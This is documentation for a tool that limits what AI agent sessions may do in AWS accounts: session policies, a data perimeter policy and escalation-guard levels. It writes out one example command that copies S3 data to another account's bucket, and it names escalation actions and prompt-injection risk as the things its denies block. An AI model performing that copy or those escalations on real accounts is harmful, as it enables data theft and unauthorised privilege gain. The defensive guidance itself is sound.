# Session policies

A session policy decides what a session may do in each AWS account. You choose it per session and profile; the Cactus role in each account is the ceiling.

**In short:** sessions get `ReadOnlyAccess` by default. Pass `-p PROFILE=POLICY` for one session, or add `policies:` rules to your configuration. With a broad policy, add the [escalation guard](#escalation-guard) and a [data perimeter](#keeping-data-in-your-accounts).

## Choosing a session policy

**For one session**, use `-p` or the Web UI's start form:

```bash
cactus ~/proj -p default=poweruser                          # a short form, a name or an ARN
cactus ~/proj -p dev=readonly -p dev=AWSLambda_FullAccess    # two policies for one profile
```

**By default**, the configuration decides: `-p PROFILE=POLICY` first, then the first rule matching the profile name, then `default`.

```yaml
policies:
  default:
    managed: [ReadOnlyAccess]
  rules:
    - match: "prod-*"
      managed: [job-function/ViewOnlyAccess]
    - match: ["dev-*", sandbox]
      managed: [ReadOnlyAccess, AWSLambda_FullAccess]
      inline: ~/.cactus/policies/dev-extra.json
```

With `default: null`, a profile that no rule matches stops the session.

**Policy names:**

- **ARN**: used as is.
- **Name**: an AWS managed policy, paths included (`job-function/ViewOnlyAccess`), else a customer managed policy in that account.
- **Short form**: case and punctuation are ignored, and `Access` is added when needed: `readonly`, `poweruser`, `viewonly`, `admin`, `securityaudit`. If several policies fit, Cactus names them and stops.

Looking up a name needs `iam:GetPolicy` and `iam:ListPolicies` on your own profile.

## Inline policies

An inline policy is a JSON document of your own ([example](../examples/policies/dev-extra.json)). It comes from a rule's `inline:`, or from `--policy-file [PROFILE=]PATH`, which replaces the rule's document for the matching profiles.

Cactus checks it locally and adds its own denies. A rule with no `Allow` is an error.

## Keeping data in your accounts

Anyone can create an S3 bucket, a queue or a topic, and the [network allowlist](egress.md) lets AWS through. With the session's credentials, the agent (or a prompt injection) could copy your data to someone else's account. `aws s3 cp s3://yours/data s3://theirs/data` copies inside AWS, never through the proxy. A data perimeter denies writes to resources of another account:

```json
{
  "Version": "2012-10-17",
  "Statement": [{
    "Sid": "KeepDataInThisAccount",
    "Effect": "Deny",
    "Action": ["s3:PutObject", "sqs:SendMessage", "sns:Publish", "lambda:InvokeFunction", "events:PutEvents",
               "kinesis:PutRecord", "kinesis:PutRecords", "firehose:PutRecord", "firehose:PutRecordBatch",
               "dynamodb:PutItem", "dynamodb:BatchWriteItem"],
    "Resource": "*",
    "Condition": {"StringNotEquals": {"aws:ResourceAccount": "${aws:PrincipalAccount}"}}
  }]
}
```

Use it as a rule's inline policy ([the file](../examples/policies/data-perimeter.json)), next to its managed policies. A rule has one inline file: if it already has one, add the statement to it.

```yaml
policies:
  default:
    managed: [PowerUserAccess]
    inline: ~/.cactus/policies/data-perimeter.json
```

- **One file for every account**: `${aws:PrincipalAccount}` is the account the session works in.
- **Your other accounts are denied too.** If sessions must write to a central bucket of your organization, compare organizations instead: `"aws:ResourceOrgID": "${aws:PrincipalOrgID}"`.
- **Add an action only if its service sets `aws:ResourceAccount`.** The [Service Authorization Reference](https://docs.aws.amazon.com/service-authorization/latest/reference/reference.html) says which do. Without the key, the condition matches and the action is denied on your own resources too.
- **Size**: it takes about 400 of the 2,048 inline characters ([Size limits](#size-limits)).
- **What it does not stop**: requests signed with other keys (someone else's, handed to the agent, or a presigned URL) need a network that inspects TLS. Changes that expose your own resources (a public bucket policy, a shared snapshot) need a narrower session policy or your organization's SCPs.

## Escalation guard

The guard adds denies against privilege escalation (using access to gain more) to the inline policy. A deny always wins, so nothing it denies can be granted back during the session.

| Level | Also denies | Use it when |
|---|---|---|
| `off` (default) | Role assumption only | The session policy is already narrow |
| `low` | Users, keys, certificates and identity providers that outlive the session; `cloudtrail:StopLogging`, `DeleteTrail` | Building and deploying (`iam:PassRole` and IAM policy edits stay) |
| `medium` | `iam:PassRole`, creating roles, changing IAM policies, trust policies, boundaries, Identity Center assignments | No IAM changes (blocks code that creates or passes roles) |
| `high` | Running code as an existing role: Lambda, Glue, SSM and ECS exec, EC2 Instance Connect, CodeBuild, CloudFormation, EC2 user data and launch templates, SageMaker presigned URLs | Reviewing or operating, not building |

Set the default with `escalation_guard:`. For one session, use `--escalation-guard` (`-g`) or the slider under *Launch options › AWS* in the Web UI.

**Automatic `medium`.** When a profile's session policy *and* its role both allow IAM escalation (typically `AdministratorAccess`), Cactus raises it to `medium`. The terminal asks first (Enter means yes); the Web UI marks the session with a yellow triangle. `PowerUserAccess` and `ReadOnlyAccess` never trigger it.

Whatever you answer, even with a level chosen, such a session also gets a deny on changing its own role, unless the role denies it already. Rewriting the role's policies would drop its denies, or the [revocation](permission-requests.md#taking-permissions-back) of the session's credentials.

## Security

- **Ceiling and denies**: nothing you choose or approve goes past the role's policy or a deny. Role assumption is always denied, so a session cannot leave its policies behind.
- **Broad policies are the risk**: `PowerUserAccess` changes most resources, `AdministratorAccess` also IAM. Start narrow and let the agent [ask for more](permission-requests.md), or add the guard.
- **Data can leave inside AWS**: the network allowlist does not see a copy to another account. Add a [data perimeter](#keeping-data-in-your-accounts).
- **Left to your organization**: the guard does not stop turning off Config, GuardDuty or Security Hub. Your service control policies (SCPs) should.

## Reference

### How permissions are decided

A session may do what both the role and its session policies allow, minus the denies.

| Layer | Set by | Example |
|---|---|---|
| Role policy (the ceiling) | [`cactus setup`](aws-setup.md), once per account | `PowerUserAccess` |
| Session policies | You: up to 10 managed policies (stored in AWS), one inline JSON document | `ReadOnlyAccess` (the default) |
| Denies | The role, and Cactus: role assumption, changes to the session's own role, and the escalation guard when on | `sts:AssumeRole*` |

Granted [permission requests](permission-requests.md) join the inline policy, under the same ceiling and denies.

**Role assumption is always denied.** The role that `cactus setup` deploys denies it itself, together with any change to the role: its policies, boundary, trust or deletion. At start, Cactus checks what the role denies with IAM's policy simulator. When the role denies both, the session policy leaves the deny out and keeps its room for your statements.

Otherwise the session policy carries the deny. That happens with another role, an older deployment of the Cactus role, a profile's [own role](cli.md#without-the-cactus-role), or when your host profile may not run the check. The table before the start shows which: `(deny sts:AssumeRole* only)` or `(none: the role denies sts:AssumeRole*)`.

### Size limits

AWS limits the inline session policy to 2,048 characters. The whole session token (all policies, compressed) has a limit too, which Cactus shows as a percentage. Cactus warns above 80% of either. Guard levels have a fixed budget (at most 256, 576 and 1,024 characters), so grants always fit. If space runs out, prefer a managed policy ARN to a long inline document.

## How it works

STS applies the session policy when Cactus assumes the role, so the limit holds whatever runs in the container. Why it is built this way: [AWS access](design/overview.md#aws-access), in [Architecture and design](design/overview.md).
